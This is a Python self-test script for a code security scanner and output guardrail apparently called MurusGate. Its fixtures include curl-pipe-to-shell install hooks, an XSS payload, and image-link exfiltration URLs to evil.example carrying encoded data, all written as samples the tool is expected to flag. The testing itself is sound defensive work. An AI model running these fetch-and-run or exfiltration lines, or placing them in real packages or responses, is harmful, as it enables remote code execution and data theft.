#!/usr/bin/env python3
"""Release-readiness checks for MurusGate (see GEMINI_FIX_GUIDE_v2.md).

Run:  python aisec_selftest_release.py

- REQUIRED checks print [PASS]/[FAIL] and decide the exit code.
- OPTIONAL checks print [PASS]/[WARN] and never fail the run.
- Never reads .env, never touches .quarantine, never opens dist/*.json contents.
- Test data that looks like secrets is assembled at runtime so the scanner
  does not flag this file itself.
"""
import http.client
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import threading
from pathlib import Path

for _s in (sys.stdout, sys.stderr):
    if _s is not None and hasattr(_s, "reconfigure"):
        try:
            _s.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass

HERE = Path(__file__).parent.resolve()
SCANNER = HERE / "ai_sec_scan.py"
sys.path.insert(0, str(HERE))

import ai_sec_scan as sc  # noqa: E402
import guardrails as gr  # noqa: E402
import dashboard_server as ds  # noqa: E402

RESULTS = []
FAKE_AWS = "AKIA" + "Q" * 16


def check(cid, desc, fn, required=True):
    try:
        ok, note = fn()
    except Exception as e:  # noqa: BLE001
        ok, note = False, f"{type(e).__name__}: {e}"
    tag = "PASS" if ok else ("FAIL" if required else "WARN")
    RESULTS.append((cid, required, ok))
    print(f"[{tag}] {cid} {desc}" + (f"  -- {note}" if note else ""))


def make_dir(files, prefix="aisec_rel_"):
    d = Path(tempfile.mkdtemp(prefix=prefix))
    for rel, content in files.items():
        p = d / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content, encoding="utf-8")
    return d


def scan(files):
    d = make_dir(files)
    try:
        return sc.scan_target(str(d))
    finally:
        shutil.rmtree(d, ignore_errors=True)


def has(findings, rule, sev=None):
    return any(f["rule"] == rule and (sev is None or f["severity"] == sev) for f in findings)


def run(cmd, cwd, timeout=120):
    return subprocess.run(cmd, cwd=str(cwd), capture_output=True, text=True, encoding="utf-8",
                          errors="replace", timeout=timeout, stdin=subprocess.DEVNULL)


def git(args, cwd):
    return run(["git", *args], cwd)


def new_repo():
    d = Path(tempfile.mkdtemp(prefix="aisec_git_"))
    git(["init", "-q"], d)
    git(["config", "user.email", "ci@example.invalid"], d)
    git(["config", "user.name", "ci"], d)
    git(["config", "core.autocrlf", "false"], d)
    return d


def install_hook(repo):
    return run([sys.executable, str(SCANNER), str(repo), "--install-hook"], HERE)


def commit(repo, msg):
    return git(["commit", "-q", "-m", msg], repo).returncode


print("== CRITICAL ==")


# ---- C1: --report works ----
def _c1():
    d = make_dir({"app.py": "import os\nos." + "system('ls')\n"})
    out = d / "r.html"
    try:
        r = run([sys.executable, str(SCANNER), str(d), "--report", str(out)], HERE, 300)
        return r.returncode == 0 and out.exists(), f"exit={r.returncode} " + (r.stderr.strip().splitlines() or [""])[-1][:120]
    finally:
        shutil.rmtree(d, ignore_errors=True)


check("R-C1", "--report generates an HTML file (exit 0)", _c1)


# ---- C2: pre-commit gate ----
def _c2_env():
    repo = new_repo()
    try:
        if install_hook(repo).returncode != 0:
            return False, "install failed"
        (repo / ".env").write_text("AWS=" + FAKE_AWS + "\n", encoding="utf-8")
        git(["add", "-f", ".env"], repo)
        rc = commit(repo, "env")
        return rc != 0, "staged .env was committed" if rc == 0 else ""
    finally:
        shutil.rmtree(repo, ignore_errors=True)


def _c2_index():
    repo = new_repo()
    try:
        install_hook(repo)
        f = repo / "s.py"
        f.write_text("key = '" + FAKE_AWS + "'\n", encoding="utf-8")
        git(["add", "s.py"], repo)
        f.write_text("key = 'none'\n", encoding="utf-8")  # working tree clean, index still dirty
        rc = commit(repo, "partial")
        return rc != 0, "secret in the index was committed" if rc == 0 else ""
    finally:
        shutil.rmtree(repo, ignore_errors=True)


def _c2_plain():
    repo = new_repo()
    try:
        install_hook(repo)
        (repo / "ok.txt").write_text("hello\n", encoding="utf-8")
        git(["add", "ok.txt"], repo)
        if commit(repo, "clean") != 0:
            return False, "clean commit was blocked"
        (repo / "t.py").write_text("key = '" + FAKE_AWS + "'\n", encoding="utf-8")
        git(["add", "t.py"], repo)
        return commit(repo, "leak") != 0, ""
    finally:
        shutil.rmtree(repo, ignore_errors=True)


def _c2_existing_hook():
    repo = new_repo()
    try:
        hook = repo / ".git" / "hooks" / "pre-commit"
        hook.write_text('#!/bin/sh\necho ran > "$(git rev-parse --show-toplevel)/.hook_ran"\nexit 0\n',
                        encoding="utf-8", newline="\n")
        os.chmod(hook, 0o755)
        install_hook(repo)
        (repo / "ok.txt").write_text("hello\n", encoding="utf-8")
        git(["add", "ok.txt"], repo)
        commit(repo, "clean")
        return (repo / ".hook_ran").exists(), "the user's previous pre-commit hook no longer runs"
    finally:
        shutil.rmtree(repo, ignore_errors=True)


def _c2_hookspath():
    repo = new_repo()
    try:
        git(["config", "core.hooksPath", ".husky/_"], repo)
        r = install_hook(repo)
        if r.returncode != 0:
            return "hooksPath" in (r.stdout + r.stderr), "refused without explaining core.hooksPath"
        return (repo / ".husky" / "_" / "pre-commit").exists(), "reported success but the hook can never run"
    finally:
        shutil.rmtree(repo, ignore_errors=True)


check("R-C2a", "hook blocks a staged .env", _c2_env)
check("R-C2b", "hook scans staged content, not the working tree", _c2_index)
check("R-C2c", "hook allows clean commits and blocks a staged secret", _c2_plain)
check("R-C2d", "--install-hook keeps an existing pre-commit hook working", _c2_existing_hook)
check("R-C2e", "--install-hook handles core.hooksPath honestly", _c2_hookspath)
check("R-C2f", "invalid --fail-on value is rejected", lambda: (
    (r := run([sys.executable, str(SCANNER), str(HERE / "docs"), "--fail-on", "HIHG"], HERE, 300)).returncode == 2,
    f"exit={r.returncode}"))


# ---- C3: .gitignore protects private / build data ----
def _c3():
    lines = {l.strip() for l in (HERE / ".gitignore").read_text(encoding="utf-8").splitlines()}
    need = {"dist/", "build/", "scan_history.json", "*.corrupt-*", "internal/"}
    missing = sorted(need - lines)
    return not missing, f"missing: {missing}" if missing else ""


check("R-C3", ".gitignore covers dist/, build/, scan_history.json, *.corrupt-*, internal/", _c3)

print("\n== HIGH ==")

# ---- H1: /api/report ----
server = ds.ThreadingHTTPServer(("127.0.0.1", 0), ds.DashboardHandler)
PORT = server.server_address[1]
threading.Thread(target=server.serve_forever, daemon=True).start()


def _h1_route():
    saved = ds.latest_scan_result
    ds.latest_scan_result = {
        "project": {"name": "t", "path": str(HERE)},
        "findings": [{"severity": "HIGH", "rule": "demo-rule", "location": "a.py:1", "detail": "d", "advice": "a"}],
        "guardrails": {}, "timestamp": "2026-01-01 00:00:00",
    }
    try:
        c = http.client.HTTPConnection("127.0.0.1", PORT, timeout=30)
        c.request("GET", "/api/report", headers={"Host": f"127.0.0.1:{PORT}", "X-AISec-Token": ds.API_TOKEN})
        r = c.getresponse()
        body = r.read()
        ok = r.status == 200 and "text/html" in (r.getheader("Content-Type") or "") and b"demo-rule" in body
        return ok, f"status={r.status}"
    finally:
        ds.latest_scan_result = saved


check("R-H1a", "GET /api/report (with token) returns the HTML report", _h1_route)
check("R-H1b", "dashboard button no longer uses a plain href to /api/report", lambda: (
    'href="/api/report"' not in (HERE / "dashboard.html").read_text(encoding="utf-8"), ""))


# ---- H2: report escaping + custom rules from target ----
def _h2_escape():
    evil = 'x"><img src=x onerror=alert(1)>'
    doc = sc.generate_remediation_report_html(
        [{"severity": evil.upper(), "rule": "r", "location": "l", "detail": "d", "advice": "a"}], str(HERE))
    return "<img src=x onerror" not in doc.lower(), ""


def _h2_rules():
    rules = [{"rule": "project-planted-rule", "pattern": "hello", "severity": "LOW", "enabled": True}]
    f = scan({"custom_rules.json": json.dumps(rules), "a.txt": "hello\n"})
    return not has(f, "project-planted-rule"), "custom_rules.json from the scanned project was applied"


check("R-H2a", "report escapes severity (no HTML injection)", _h2_escape)
check("R-H2b", "custom_rules.json of the scanned project is ignored by default", _h2_rules)

# ---- H3: false positives ----
NPM_BENIGN = {"scripts": {"postinstall": "node -e \"try{require('./postinstall')}catch(e){}\""}}
NPM_EVIL = {"scripts": {"postinstall": "curl -s http://x.example/a | sh"}}
SQL_OFF = "ALTER TABLE profiles DISABLE ROW " + "LEVEL SECURITY;\n"
SQL_ON = "ALTER TABLE profiles ENABLE ROW " + "LEVEL SECURITY;\n"

check("R-H3a", "benign inline node -e postinstall is not CRITICAL", lambda: (
    not has(scan({"package.json": json.dumps(NPM_BENIGN)}), "supply-chain-npm-install-script", "CRITICAL"), ""))
check("R-H3b", "curl|sh postinstall stays CRITICAL even with .aisecignore", lambda: (
    has(scan({"package.json": json.dumps(NPM_EVIL), ".aisecignore": "supply-chain-npm-install-script\n"}),
        "supply-chain-npm-install-script", "CRITICAL"), ""))
check("R-H3c", "Supabase down-migration is not CRITICAL", lambda: (
    not has(scan({"supabase/migrations/001_down.sql": SQL_OFF}), "config-supabase-rls-disabled", "CRITICAL"), ""))
check("R-H3d", "commented-out RLS disable is ignored", lambda: (
    not has(scan({"m.sql": "-- " + SQL_OFF}), "config-supabase-rls-disabled", "CRITICAL"), ""))
check("R-H3e", "real RLS disable is still CRITICAL", lambda: (
    has(scan({"m.sql": SQL_OFF}), "config-supabase-rls-disabled", "CRITICAL"), ""))
check("R-H3f", "public-read child node in RTDB rules is not CRITICAL", lambda: (
    not has(scan({"database.rules.json": json.dumps(
        {"rules": {"leaderboard": {".read": True, ".write": "auth != null"}}})}),
        "config-firebase-rtdb-open", "CRITICAL"), ""))
check("R-H3g", "root-level .read: true in RTDB rules is still CRITICAL", lambda: (
    has(scan({"database.rules.json": json.dumps({"rules": {".read": True}})}),
        "config-firebase-rtdb-open", "CRITICAL"), ""))


# ---- H4: self-scan is clean ----
def _h4():
    f = sc.scan_target(str(HERE))
    bad = [f"{x['severity']} {x['rule']} @ {x['location']}" for x in f if x["severity"] in ("CRITICAL", "HIGH")]
    return not bad, "; ".join(bad[:8]) + (" ..." if len(bad) > 8 else "")


check("R-H4", "scanning this repo gives 0 CRITICAL and 0 HIGH", _h4)


# ---- H5: packaging ----
def _h5_version():
    pyproject = (HERE / "pyproject.toml").read_text(encoding="utf-8")
    try:
        import tomllib  # Python 3.11+
        pv = tomllib.loads(pyproject)["project"]["version"]
    except ModuleNotFoundError:  # Python 3.10: stdlib has no TOML parser
        m = re.search(r'(?ms)^\[project\]\s*$.*?^version\s*=\s*"([^"]+)"', pyproject)
        pv = m.group(1) if m else None
    sv = getattr(sc, "__version__", None)
    places = {
        "README.md": (HERE / "README.md").read_text(encoding="utf-8"),
        "docs/index.html": (HERE / "docs" / "index.html").read_text(encoding="utf-8"),
        "CHANGELOG.md": (HERE / "CHANGELOG.md").read_text(encoding="utf-8"),
    }
    missing = [k for k, t in places.items() if not sv or sv not in t]
    return bool(sv) and pv == sv and not missing, f"pyproject={pv} __version__={sv} missing_in={missing}"


check("R-H5a", "dashboard_server.main() exists (pyproject entry point)", lambda: (
    callable(getattr(ds, "main", None)), ""))
check("R-H5b", "one version everywhere (pyproject, __version__, README, docs, CHANGELOG)", _h5_version)

print("\n== MEDIUM ==")


# ---- M3: fail-open ----
def _m3():
    tmp = Path(tempfile.mkdtemp(prefix="aisec_m3_"))
    saved = (ds.ai_sec_scan.scan_target, ds.REPORT_FILE, ds.HISTORY_FILE)

    def boom(*a, **k):
        raise RuntimeError("simulated scanner crash")

    ds.ai_sec_scan.scan_target = boom
    ds.REPORT_FILE, ds.HISTORY_FILE = tmp / "r.json", tmp / "h.json"
    try:
        res = ds.run_full_scan(0)
        return has(res["findings"], "scan-error"), "a crashed scan shows as 0 findings (100% score)"
    finally:
        ds.ai_sec_scan.scan_target, ds.REPORT_FILE, ds.HISTORY_FILE = saved
        shutil.rmtree(tmp, ignore_errors=True)


check("R-M3", "a crashed scan is reported as scan-error, not as clean", _m3)


# ---- M4: action.yml ----
def _m4():
    text = (HERE / "action.yml").read_text(encoding="utf-8")
    run_blocks = re.findall(r"run:\s*\|\n((?:[ \t]+.*\n?)+)", text)
    bad = [b for b in run_blocks if "${{" in b]
    return not bad, "run: block still interpolates ${{ ... }}"


check("R-M4", "action.yml passes inputs via env:, not inline in run:", _m4)


def _m7_marketplace():
    """GitHub Marketplace rejects a release whose action.yml metadata breaks its rules
    (found when publishing v1.2.1: the description was 128 characters)."""
    yml = (HERE / "action.yml").read_text(encoding="utf-8")
    name = re.search(r"^name:\s*'?\"?(.*?)'?\"?\s*$", yml, re.M)
    desc = re.search(r"^description:\s*'?\"?(.*?)'?\"?\s*$", yml, re.M)
    icon = re.search(r"^\s+icon:\s*'?\"?([\w-]+)", yml, re.M)
    color = re.search(r"^\s+color:\s*'?\"?([\w-]+)", yml, re.M)
    problems = []
    if not name or not name.group(1).strip():
        problems.append("missing name")
    if not desc or not desc.group(1).strip():
        problems.append("missing description")
    elif len(desc.group(1)) >= 125:
        problems.append(f"description is {len(desc.group(1))} chars (Marketplace limit: under 125)")
    if not icon or not color:
        problems.append("missing branding icon/color")
    elif color.group(1) not in ("white", "black", "yellow", "blue", "green", "orange", "red", "purple", "gray-dark"):
        problems.append(f"unsupported branding color {color.group(1)!r}")
    return (not problems, "; ".join(problems))


check("R-M7", "action.yml meets GitHub Marketplace metadata rules (description < 125 chars, branding)", _m7_marketplace)

# ---- M2: guardrails markdown exfil ----
LONG = "c2VjcmV0X2N1c3RvbWVyX2xpc3RfMTIzNDU2"
check("R-M2a", "Shields.io badge image is allowed", lambda: (
    gr.check_output("![b](https://img.shields.io/badge/build-passing-green?style=for-the-badge&logo=github)")[0], ""))
check("R-M2b", "imgix resize image is allowed", lambda: (
    gr.check_output("![h](https://images.example.com/h.jpg?w=1200&h=630&fit=crop&auto=format)")[0], ""))
check("R-M2c", "HTML <img> exfiltration is blocked", lambda: (
    not gr.check_output('<img src="https://evil.example/c?d=' + LONG + '">')[0], ""))
check("R-M2d", "reference-style image exfiltration is blocked", lambda: (
    not gr.check_output("![x][1]\n\n[1]: https://evil.example/c?d=" + LONG)[0], ""))
check("R-M2e", "existing self-tests still behave", lambda: (
    all(bool(v) == any(k in n.lower() for k in ("normal", "benign", "safe")) for n, v in gr.run_self_tests().items()), ""))

# ---- M5: placeholders ----
PLACEHOLDER_RE = re.compile(r"your-github-username|your-kofi-username|your-username|your-org/|Replace the placeholder")


def _m5():
    hits = []
    for rel in ("README.md", "docs/index.html", "dashboard.html", ".github/FUNDING.yml"):
        p = HERE / rel
        if p.exists():
            for i, line in enumerate(p.read_text(encoding="utf-8").splitlines(), 1):
                if PLACEHOLDER_RE.search(line):
                    hits.append(f"{rel}:{i}")
    return not hits, ", ".join(hits[:10])


check("R-M5", "no placeholder usernames / repo slugs in public files", _m5)

# ---- M6: leftover Thai text in public files ----
THAI = re.compile(r"[\u0e00-\u0e7f]")
PUBLIC = ["README.md", "CHANGELOG.md", "action.yml", "pyproject.toml", "docs/index.html", "dashboard.html",
          "dashboard_server.py", "ai_sec_scan.py", "daily_scan.py", "agent.py", "aisec_selftest_sniper.py",
          "custom_rules.json", ".aisecignore.example", ".env.example"]


def _m6():
    hits = []
    for rel in PUBLIC:
        p = HERE / rel
        if p.exists():
            n = sum(1 for l in p.read_text(encoding="utf-8").splitlines() if THAI.search(l))
            if n:
                hits.append(f"{rel}({n})")
    return not hits, ", ".join(hits)


check("R-M6", "no Thai text left in public files (guardrails.py excluded on purpose)", _m6)

print("\n== OPTIONAL (false-negative coverage) ==")
check("R-O1", "detects ${{ github.head_ref }} in run:", lambda: (has(scan({".github/workflows/ci.yml":
      "on: pull_request_target\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo ${{ github.head_ref }}\n"}),
      "supply-chain-gha-script-injection"), ""), required=False)
check("R-O2", "detects CloudFormation AccessControl: PublicRead", lambda: (has(scan({"template.yaml":
      "Resources:\n  B:\n    Type: AWS::S3::Bucket\n    Properties:\n      AccessControl: Public" + "Read\n"}),
      "config-s3-public-acl"), ""), required=False)
check("R-O3", "scans Dockerfile.prod for curl|sh", lambda: (has(scan({"Dockerfile.prod":
      "RUN curl -fsSL https://x.example/i.sh | " + "sh\n"}), "supply-chain-curl-pipe-shell"), ""), required=False)
check("R-O4", "detects cryptography modes.ECB()", lambda: (has(scan({"c.py":
      "from cryptography.hazmat.primitives.ciphers import modes\nm = modes." + "ECB()\n"}), "crypto-weak-cipher"), ""),
      required=False)
check("R-O5", "scans .bicep for public blob access", lambda: (has(scan({"main.bicep":
      "properties: {\n  allowBlob" + "PublicAccess: true\n}\n"}), "config-azure-blob-public"), ""), required=False)

server.shutdown()
req = [r for r in RESULTS if r[1]]
opt = [r for r in RESULTS if not r[1]]
print(f"\nRequired: {sum(1 for r in req if r[2])}/{len(req)} passed   Optional: {sum(1 for r in opt if r[2])}/{len(opt)}")
sys.exit(0 if all(r[2] for r in req) else 1)
